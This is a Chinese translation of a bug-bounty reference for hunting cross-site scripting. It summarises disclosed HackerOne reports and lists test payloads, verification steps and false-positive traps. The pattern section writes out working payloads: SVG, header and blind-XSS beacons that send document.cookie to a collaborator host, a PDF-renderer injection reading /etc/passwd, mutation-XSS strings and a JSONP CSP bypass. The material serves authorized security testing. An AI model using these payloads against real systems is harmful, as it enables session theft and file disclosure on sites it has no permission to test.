> 简体中文参考译本，与英文原文不一致时以英文原文为准。英文原文：[docs/disclosed-reports/hunt-xss.md](../../disclosed-reports/hunt-xss.md)

# hunt-xss：模式库

> `hunt-xss` 背后的模式与可验证的公开示例。这是操作者级别的参考，并非完整枚举。**以下引用的 29 篇**均为可点击、内容经核实的 HackerOne 披露报告；其下的研究条目（Heyes/PortSwigger、Cure53、Shopify 类别、JSONP-CVE 模式）是保留原样的主题级依据，其余模式来自公开披露的操作者知识。本技能的 `report_count` 此前在没有支撑语料库的情况下断言，现按本目录 README 的约定，核对为实际引用的数量（29）。

当 XSS 结合特权上下文（管理 UI、计费流程、SSO 回调）、持久化投递（存储型 payload、盲打投递到内部控制台）和范围升级（cookie 外泄、CSRF 链、ATO）时，才能带来回报。以下模式聚焦于真实已公开披露报告中反复出现的原语：头反射、DOM 汇聚点（sink）、变异 XSS、SVG、CSP 绕过以及盲打 XSS 工作流。每个模式都包含证明形态，因为 XSS 是最容易在并不存在时*自以为*拥有的漏洞类别。

## 引用公开示例

### 通过 Markdown、wiki 和图表渲染器的存储型 XSS

- **来源：** 一个 Git 托管平台为其 Markdown 渲染中的清理器缺口支付了金额最高的两笔 XSS 赏金：一个让攻击者输入突破设计链接过滤器的链接引用模式（<https://hackerone.com/reports/1212067>，$16,000），以及一个 Kroki 图表 `pre` 块，将任意属性注入生成的 `img` 标签（<https://hackerone.com/reports/1731349>，$13,950）。同一平台，同一类别：一个 RDoc wiki 页面通过可链接图片语法放行了通常会被清理的标签（<https://hackerone.com/reports/662287>，$3,500），以及一个 wiki 特有的层级链接 Markdown payload（<https://hackerone.com/reports/526325>）。一个托管博客平台通过损坏的 iframe/锚点变异序列渲染评论或帖子正文（<https://hackerone.com/reports/733248>），一个讨论平台的定时发帖 Markdown 解析器接受 `javascript:` 超链接，因为链接过滤仅在客户端运行（<https://hackerone.com/reports/1930763>，$5,000）。
- **模式形态：** 富文本渲染器是现代应用中价值最高的存储型 XSS 面：Markdown、wiki 标记、图表嵌入和经清理的 HTML 都会让攻击者文本在带白名单的解析器中往返，而每个白名单都有缺口。payload 会落入特权用户（员工、版主、管理员）阅读的内容中。
- **关键技巧：** 不要盲目对清理器做模糊测试。先阅读渲染器的源码或语法，找到它视为安全的构造（链接目标、图片属性、代码/图表块），然后变异该构造：嵌套引用模式、通过生成标签注入属性，以及过滤器只在客户端/服务端分割的一侧检查的 URI 方案。

### 普通资料和表单字段中的存储型 XSS

- **来源：** 一个零售商的订单表单将 payload 存储在账单地址字段中，在员工审核订单时触发（<https://hackerone.com/reports/411690>）。一个社区平台的私信组件在用户之间渲染 HTML（<https://hackerone.com/reports/487081>）。一个项目管理追踪器使用未转义的用户可控工作流关键词构造删除按钮（<https://hackerone.com/reports/643908>）。一个广告平台通过上传的 MP4 存储 payload，其内容在用户浏览器中执行（<https://hackerone.com/reports/2306491>）。
- **模式形态：** 所有人都跳过的字段（地址行、显示名称、消息正文、上传文件名）因无人预期其中会有 HTML 而未转义地存储，随后渲染到预期可信数据的后台视图中。
- **关键技巧：** 将每条写入路径映射到其读取路径。写入侧常被过滤，而某个不起眼的读取方（账单审核页、管理员订单视图）却原样渲染。名称和地址中的 payload 存活最久，因为它们会复制到导出和集成中。

### 邮件和聊天客户端中的存储型 XSS

- **来源：** 一个邮件服务的 HTML 清理器被原始 HTML 邮件绕过，在收件人邮箱中执行脚本（<https://hackerone.com/reports/982291>，$5,000）。一个游戏平台的 React 聊天客户端尽管有框架默认防护仍不安全地渲染消息内容（<https://hackerone.com/reports/409850>，$7,500）。
- **模式形态：** 邮件和聊天是拥有确定受害者的存储型 XSS：payload 被投递到目标收件箱，并在其阅读时立即渲染。这些面的清理器是定制的（邮件 HTML 天生具有敌意），而定制的清理器总会失守。
- **关键技巧：** 通过真实通道（原始 SMTP、实际消息 API）发送 payload，而不是 Web 编辑器，因为编辑器常会编码后端清理器本会遗漏的内容。框架渲染的客户端败在组件之间的接缝：在框架转义之外注入消息 HTML 的地方。

### 盲打内部面板的 XSS

- **来源：** 支持表单字段中的 payload 在一个社交网络的内部分析面板上执行，该面板只能由员工访问（<https://hackerone.com/reports/1207040>）。种在一个测试商店员工显示名称中的 payload 多年后在一个电商平台的内部管理面板中触发（<https://hackerone.com/reports/946053>）。上传图片文件名中的 payload 在支持员工查看聊天附件时执行（<https://hackerone.com/reports/1010466>，$1,000）。
- **模式形态：** 你看不到执行上下文，因此 payload 要主动回连：将其种在员工最终会查看的任何字段（支持工单、姓名、User-Agent、文件名）中，并收集带有面板 URL、cookie 和 DOM 的回调。
- **关键技巧：** 为 payload 加入检测，将 `document.location`、`document.cookie` 和 DOM 截图上报回你的监听器，并同时在多种字段类型中留下信标。946053 案例展示了时间上的现实：盲打 XSS 可潜伏数年，直到新的内部工具渲染旧字段。

### 参数和端点中的反射型 XSS

- **来源：** 一个漏洞赏金平台自己的营销端点反射了 payload（<https://hackerone.com/reports/840759>，$500）。一家网约车公司收购的 WordPress 资产附带一个含反射型 XSS 及敏感表单数据暴露的插件（<https://hackerone.com/reports/340431>，$4,000）。一个视频平台在多个端点反射 region 参数（<https://hackerone.com/reports/1350887>）。一个约会应用反射消息内容（<https://hackerone.com/reports/739601>，$1,000）。一个网约车邮件活动子域反射语言参数（<https://hackerone.com/reports/156098>）。
- **模式形态：** 查询和路径参数未经编码即回显到 HTML。价值在于没人测试的端点：营销页面、错误模板、活动子域以及主 SDLC 之外的收购公司资产。
- **关键技巧：** 在构造 payload 前先测试反射上下文：位于属性、脚本块或 URL 内的反射值各需要不同的转义序列。旧式子域和收购资产运行没有集中编码的旧框架，因此逐参数扫描它们。

### 登录、SSO 和重定向流程中的 XSS

- **来源：** 一个消息平台的 OAuth2 登录流程反射了一个参数，使得通过恶意链接窃取凭据成为可能（<https://hackerone.com/reports/697099>，$1,989）。一个讨论平台的账户域将登录后重定向参数在受害者完成认证后变为 XSS（<https://hackerone.com/reports/1962645>，$5,000）。一个电商平台的“使用 Google 登录”流程渲染了未清理的值（<https://hackerone.com/reports/691611>，$1,750）。一个广告平台的登录将开放重定向与未过滤的 `javascript:` URI 结合（<https://hackerone.com/reports/683298>，$1,540）。一个设备管理实例上暴露的旧式 Swagger UI 将构造的 URL 转为 XSS（<https://hackerone.com/reports/1444682>，$9,400）。
- **模式形态：** 认证面在结构上就把 XSS 转化为 ATO：受害者处于登录过程中，cookie 正在被设置，OAuth 回调已经携带令牌。接受 `javascript:` 或反射进登录后页面的重定向参数绕过了大多数 CSRF 式防御。
- **关键技巧：** 测试整个流程而非仅表单：回调参数、`dest`/`return`/`continue` URL、IdP 错误消息以及同域上的旧式 API 文档。仅在认证后才触发的反射值仍具有完整影响，因为受害者点击攻击者的链接并以自己的身份登录。

### 基于 cookie 的 XSS 升级为账户接管

- **来源：** 一个写作助手网站将通常由服务端设置的 cookie 未经清理地反射进 DOM，第二个缺陷又让攻击者能固定该 cookie 的值，将 self-XSS 变成 ATO（<https://hackerone.com/reports/534450>）。一个评论平台将 `guvo` cookie 反射进 HTML；与后端问题结合后，成为登录键盘记录器和账户关联 ATO（<https://hackerone.com/reports/2010530>）。一个图片主机的存储型资料 XSS 在受害者自己的资料视图中持续存在（<https://hackerone.com/reports/484434>）。一个聊天平台的实时跟踪脚本将 `location.hash` 参数未经清理地传入第三方调用（<https://hackerone.com/reports/146336>）。
- **模式形态：** cookie 反射型 XSS 看起来只影响自身，直到你找到能设置该 cookie 的原语：兄弟子域写入、CRLF 或 cookie 注入漏洞，或将参数回显到 `Set-Cookie` 的端点。利用链才是漏洞。
- **关键技巧：** 在未寻找设置原语之前，绝不要将 cookie 或 hash 反射型 XSS 报告为 self-XSS。子域 cookie 作用域（`Domain=.example.com`）意味着任何被遗忘的博客或帮助中心都能种下主应用会反射的 cookie。

### Gareth Heyes / PortSwigger DOM XSS 与 mXSS 研究

- **来源：** PortSwigger Research，Gareth Heyes 等人多年的工作成果。主题包括 DOM XSS wiki、变异 XSS 目录以及“DOM Invader”Burp 工具。可在 portswigger.net/research 搜索；引用主题而非具体 URL。
- **模式形态：** 一类 payload 从不经过服务器往返的 XSS。攻击者控制 fragment、`window.name`、`postMessage` payload 或导入的 JSON，客户端脚本未经转义即将该数据写入汇聚点（`innerHTML`、`document.write`、`eval`、接收字符串的 `setTimeout`、`srcdoc`）。服务端扫描器完全无法发现。
- **关键技巧：** 变异 XSS 变体利用了浏览器在 HTML 进入属性或命名空间再出来时会*重新规范化* HTML 这一事实：一个作为 HTML 看似惰性的字符串，在经历 `innerHTML = node.innerHTML` 往返后可能变成可执行的 HTML。
- **为何重要：** DOM XSS 和 mXSS 完全绕过服务端清理器，这意味着它们绕过大多数 WAF 和大多数渗透测试范围。它们持续带来回报，因为受影响的代码路径位于受信任的 SPA 和管理 SPA 中，一个 payload 就能触及会话存储。

### Mario Heiderich / Cure53 SVG 与命名空间 XSS 研究

- **来源：** Cure53 发表了关于 SVG XSS、命名空间混淆以及 HTML 清理器局限性的研究（DOMPurify 由该团队维护）。按主题搜索；SVG-foreignObject 和命名空间切换原语在 HTML5 安全文献中有充分记载。
- **模式形态：** SVG 是一种 XML 方言，可原生嵌入 `<script>`，也可包含携带任意 HTML 的 `<foreignObject>`。接受 SVG 上传（头像、资料图片、徽章、社交分享缩略图）并以 `Content-Type: image/svg+xml` 提供服务的应用，会在文件作为顶层导航加载时执行其中的嵌入脚本，在部分上下文中内联渲染时也会执行。
- **关键技巧：** SVG XSS 绕过仅检查 magic bytes 的图片类型验证（`<svg>` 是文本，但会解码第一帧的图片验证器将其接受为有效图形）。它还绕过 CSP 的 `img-src` 检查，因为导航上下文是 `script-src` 而非 `img-src`。
- **为何重要：** SVG 在 2025 年仍是反复出现的 XSS 载体，因为该格式的双重性质（图片和文档）会困住那些认为“MIME = 图片，因此没有脚本”的开发者。

### Shopify XSS 类别（长期存在的模式）

- **来源：** Shopify 的公开漏洞赏金项目（HackerOne `shopify`）已在其主域、管理后台和 `*.myshopify.com` 租户面上披露了许多 XSS 报告。引用项目/类别而非具体报告编号。Shopify 项目历来是业界披露 XSS 最多的项目之一。
- **模式形态：** 多租户 SaaS 中，一个租户的内容（主题模板、商品描述、应用安装面）在另一租户的管理上下文中渲染，或客户提供的内容（购物车备注、订单元数据、上传文件名）未经转义即渲染在商家管理视图中。
- **关键技巧：** 商家管理上下文是*特权的*：商家查看订单时触发的存储型 XSS 可读取商家 API 令牌、转向计费系统并串联至 ATO。难点在于找到未清理的跨租户边界，而不是绕过现代 XSS 过滤器。
- **为何重要：** 这是操作者学习管理视图中的存储型 XSS 的案例：在客户可控字段中种入 payload，等待管理员查看，通过盲打 XSS 回调（OOB）验证。

### 通过 JSONP 白名单绕过 CSP（CVE 目录中的通用模式）

- **来源：** 过去十年中多个 CVE 和漏洞赏金披露针对将 Google 服务（`accounts.google.com`、`www.google.com/complete/search`）、Yandex、Twitter 小部件或大型 CDN 列入 CSP 白名单的站点，这些站点随后遭受 XSS，因为被列入白名单的源提供会反射攻击者控制回调名的 JSONP 端点。
- **模式形态：** 目标 CSP 很严格：`default-src 'self'; script-src 'self' https://www.google.com`。攻击者注入符合策略的 `<script src="https://www.google.com/complete/search?client=hp&callback=alert(1)">`。JSONP 端点输出 `alert(1)({...})`，在目标源中执行回调。
- **关键技巧：** 针对第三方源的 CSP 白名单必须根据该源上*全部*输出脚本的端点来评估。任何提供 JSONP、反射 JavaScript 或用户内容端点的 CDN 主机名在 `script-src` 中都*不*安全。
- **为何重要：** 接手“我们有 CSP，XSS 已缓解”这一目标的操作者，在放弃候选汇聚点之前，应先在 CSP 白名单中搜索已知承载 JSONP 的主机。

---

## 模式库

### 通过错误页面中的头反射实现反射型 XSS

- **何时怀疑：** 应用将 `Host`、`X-Forwarded-Host`、`Referer`、`User-Agent` 或自定义头回显到 HTML 响应（错误页面、登录表单 action、重定向模板）中。
- **测试：** `curl -H 'X-Forwarded-Host: x"><svg onload=fetch("//<collab>/x")>' https://target/`。检查响应体中是否在 HTML 上下文中出现字面 payload。
- **验证：** 向 Collaborator 产生带*浏览器 User-Agent* 的 OOB 回调（你的 curl 不会执行 JS；只有当真实受害者浏览器解析响应时回调才会触发）。替代方案：将响应粘贴到本地浏览器并确认 `alert` 触发。
- **赏金级别理由：** 通常为中危；若受影响页面处于特权上下文（管理员登录、SSO 回调）且可劫持受害者会话，则为高危。

### 通过 `location.hash` / `window.name` 的 DOM XSS

- **何时怀疑：** 单页应用中，你发现 `document.location.hash.slice(1)` 或 `window.name` 被读入 `innerHTML`、`document.write` 或 `eval` 之类的汇聚点。Burp DOM Invader 会标记它。
- **测试：** 访问 `https://target/page#<img src=x onerror=alert(1)>`。对于 `window.name`，托管一个父页面，设置 `window.name='<payload>'` 后导航到目标。
- **验证：** `alert` 在你的浏览器中触发，而 payload 从未出现在服务器响应中。
- **赏金级别理由：** 视上下文为中危至高危。存储型 DOM XSS（payload 通过 localStorage 持久化）回报更高。

### postMessage 源检查绕过

- **何时怀疑：** 页面注册了 `window.addEventListener('message', handler)`，其中 `handler` 未严格检查 `event.origin`，或使用 `indexOf` / `startsWith` 检查而放行 `https://target.attacker.com`。
- **测试：** 在攻击者控制的源托管页面，将目标放入 `iframe`，调用 `iframe.contentWindow.postMessage(payload, '*')`。如果处理程序信任消息并将 payload 数据送达 DOM 汇聚点，你就得到了 XSS。
- **验证：** postMessage 之后 `alert` 在目标源上触发。
- **赏金级别理由：** 当处理程序位于敏感页面时为高危；通过 XSS 到 ATO 串联。

### 通过 `innerHTML` 往返的变异 XSS

- **何时怀疑：** 应用使用清理器（DOMPurify、sanitize-html），但随后通过 `element.innerHTML` 重新序列化已清理的 DOM，或将其复制到不同命名空间（HTML → SVG、HTML → MathML）。
- **测试：** 使用已知的 mXSS payload：历史示例包括 `<svg><style><img src=x onerror=alert(1)>` 风格的命名空间翻转，以及 `<noscript><p title="</noscript><img src=x onerror=alert(1)>"></p>` 构造。有持续维护的 payload 列表；针对清理器的当前版本进行迭代。
- **验证：** payload 在某个下游渲染上下文中存活并通过清理器并触发。
- **赏金级别理由：** 高危。mXSS 绕过较少见且通常能触及特权上下文。

### SVG 文件上传 XSS

- **何时怀疑：** 头像 / 资料图片 / 分享缩略图上传接受 SVG，或按 MIME 接受文件而不验证 XML 内容。响应在同源 URL 提供该文件。
- **测试：** 上传包含 `<svg xmlns="http://www.w3.org/2000/svg"><script>fetch('//<collab>/x?'+document.cookie)</script></svg>` 的 SVG。直接访问提供该文件的 URL（顶层导航）。
- **验证：** OOB 回调携带受害者的 cookie（在第二个浏览器中使用受害者测试账户）。
- **赏金级别理由：** 视 cookie 作用域为高危至严重（HttpOnly 可挫败 cookie 外泄；利用链转向 CSRF 或页内操作）。

### 盲打管理 / SOC 控制台的 XSS

- **何时怀疑：** 任何会往返至内部查看器的字段：错误消息参数、审计日志用户名、支持工单正文、上传文件名、User-Agent、Referer、联系表单邮箱字段、注册用户名。
- **测试：** `<svg onload=fetch('//bxss-<sink>-<random>.<collab>/x')>`。在评估项目*早期*种入，并让监听器保持开放数小时或数天。为每个汇聚点打子标签（不同的 `<sink>` 标签），以便回调识别触发路径。
- **验证：** 来自浏览器 User-Agent 的 OOB 请求，源 IP 属于非目标 IP 段（SOC 分析师的办公室或企业 VPN）。
- **赏金级别理由：** 当触发上下文为管理控制台时为高危；能获得赏金，因为影响是“内部会话窃取”。

### 通过 JSONP 白名单绕过 CSP

- **何时怀疑：** CSP `script-src` 列出了已知提供 JSONP 的第三方主机（`accounts.google.com`、`www.google.com`、若干 CDN 主机）。
- **测试：** 在目标的策略下找到能让你注入 `<script src="https://<allowlisted>/jsonp?callback=PAYLOAD">` 的同源 XSS 汇聚点。JSONP 端点会将 `PAYLOAD` 反射为函数调用。
- **验证：** 尽管实施了 CSP，payload 仍执行。
- **赏金级别理由：** 高危。绕过了项目很可能已付费部署的防御。

### 通过 `strict-dynamic` 和孤立 nonce 绕过 CSP

- **何时怀疑：** CSP 使用带 nonce 的 `'strict-dynamic'`，但页面还包含使用 `document.createElement('script')` + 攻击者可控 `src` 的脚本。在 `strict-dynamic` 下，由已受信任脚本创建的任何脚本都受信任。
- **测试：** 找到能触达 `appendChild` 并插入 src 由你控制的 `<script>` 元素的同源 DOM 注入。
- **验证：** 尽管没有内联注入，脚本仍在 strict-dynamic 下执行。
- **赏金级别理由：** 高危。

### 通过点击劫持 / 登录 CSRF 升级的 self-XSS

- **何时怀疑：** 你发现一个仅在已登录用户本人处触发的 XSS（例如在资料编辑预览中）。单独来看，它是 self-XSS，不支付任何赏金。
- **测试：** 与登录 CSRF 结合（强迫受害者登录*攻击者的*账户），使 self-XSS 现在在受害者的浏览器上下文中、但处于攻击者的会话内触发。替代方案：与点击劫持的 iframe 结合，在受害者已登录时触发操作。
- **验证：** 受害者浏览器通过该链执行 payload。
- **赏金级别理由：** 单独的 self-XSS = 0。与登录 CSRF 或点击劫持串联的 self-XSS，若提供可用的 PoC 视频，则为中危至高危。

### 通过 Markdown 渲染边界情况触发 XSS

- **何时怀疑：** 应用接受 Markdown：评论、issue、wiki 页面、个人简介。渲染器为 `marked`、`markdown-it`、`commonmark` 或 `kramdown`。
- **测试：** 针对各渲染器的边界情况：`[xss](javascript://%0aalert(1))`、`![xss](javascript:alert(1))`（较旧的渲染器）；若渲染器允许原始 HTML，则尝试 HTML 直通（在 markdown 正文中放入 `<img onerror=alert(1) src=x>`）。
- **验证：** 查看渲染后的页面时 `alert` 触发。
- **赏金级别理由：** 视渲染内容的查看位置为中危至高危。

### 通过 PDF / 报告生成触发 XSS

- **何时怀疑：** 目标接受攻击者控制的字段并生成 PDF 或 HTML 报告（发票、收据、导出）。后端渲染器为 wkhtmltopdf、无头 Chrome 或 weasyprint。
- **测试：** 注入 `<script>fetch('http://<collab>/x?file://etc/passwd')</script>` 和 `<img src="file:///etc/passwd">`。Wkhtmltopdf 历史上允许从渲染的 HTML 加载 `file://`。
- **验证：** 来自渲染服务器的 OOB 回调（不是你的浏览器，是服务端渲染），携带泄露的文件内容。
- **赏金级别理由：** 高危至严重。常跨越到 SSRF 和本地文件读取领域。

### 通过 `target="_blank"` 逆向标签劫持链触发 XSS

- **何时怀疑：** 用户控制的链接以 `target="_blank"` 渲染，但没有 `rel="noopener"`。单独不是 XSS；可串联。
- **测试：** 种入打开攻击者页面的链接；攻击者页面将 `window.opener.location` 重定向到钓鱼目标。与原页面上的反射型 XSS 串联，进行完整的会话窃取演示。
- **验证：** 逆向标签劫持 PoC 视频。
- **赏金级别理由：** 单独为低危；仅在串联时计入。

### 通过文件上传功能中的文件名触发存储型 XSS

- **何时怀疑：** 上传功能原样存储原始文件名，并在文件列表页渲染它。
- **测试：** 上传名为 `<svg onload=alert(1)>.png` 的文件。有些平台会保留文件名；如果列表原样渲染，payload 就会触发。
- **验证：** `alert` 在列表页触发。
- **赏金级别理由：** 通常为中危；若列表被管理员/支持人员查看则更高。

---

## 反模式（误报陷阱）

### “反射”被 URL 编码或 HTML 编码

- **看起来像：** 你的 payload `<script>alert(1)</script>` 出现在响应中。
- **实际是：** 仔细看。如果响应显示 `&lt;script&gt;alert(1)&lt;/script&gt;` 或 `%3Cscript%3E`，框架已经编码了它。浏览器会在页面内渲染文本“script”，而不会执行它。
- **如何证伪：** 将响应保存到磁盘并在浏览器中打开。如果没有 alert 触发，那就是作为编码文本的反射，而非 XSS。页面做了正确的事。

### 将 WAF 对 `<` 的拒绝声称为“需要绕过过滤器”

- **看起来像：** ASP.NET 请求验证器或 WAF 对包含 `<` 的 payload 返回 500 / 403。操作者想寻找绕过。
- **实际是：** 框架阻止的是*输入*，而不是*输出*。数据从未到达应用的输出路径。找到替代字符绕过并不能使这成为 XSS；它只是让请求通过，随后被安全编码。
- **如何证伪：** 找到*确实*未经编码到达输出的输入（某个头、不同参数、cookie）。如果每条 payload 路径在输出时都被编码，那这是已加固的应用，而非可绕过的应用。经验参考（授权的 SharePoint 评估项目）：请求验证器在存储前阻止 `<`；编码绕过无济于事。

### 响应体中的自然语言碰撞

- **看起来像：** 你提交 `xsstest123` 作为 payload，并在响应体中观察到 `xsstest123`。看起来像被反射。
- **实际是：** 有时响应体确实包含该子串，原因与你的输入无关：分页状态、搜索结果、词典单词碰撞。若无法确认*反射由你的输入驱动*，就无法证明 XSS。
- **如何证伪：** 使用唯一的密码学随机标记（32 个十六进制字符）。如果只有该字面标记出现，才是真正的反射。然后升级为真正的 HTML/JS payload；如果此时编码介入，那就是带输出编码的反射，而非 XSS。

### `Content-Type: text/plain` 或 `application/json` 反射

- **看起来像：** 你的 payload 出现在响应体中，但响应为 `Content-Type: text/plain` 或 `application/json`。
- **实际是：** 浏览器不会在纯文本或 JSON 响应中渲染 HTML 或执行 JS（旧 IE 的罕见 MIME 嗅探情况除外，现代范围不考虑）。反射是真实的，但无活性。
- **如何证伪：** 在当前浏览器中打开该响应。如果它把原始字节显示为文本，就不是 XSS。如果你能找到让同一端点返回 `text/html` 的方法（Accept 头技巧、format=html 参数、缺少 `X-Content-Type-Options: nosniff` + IE），再重新考虑。
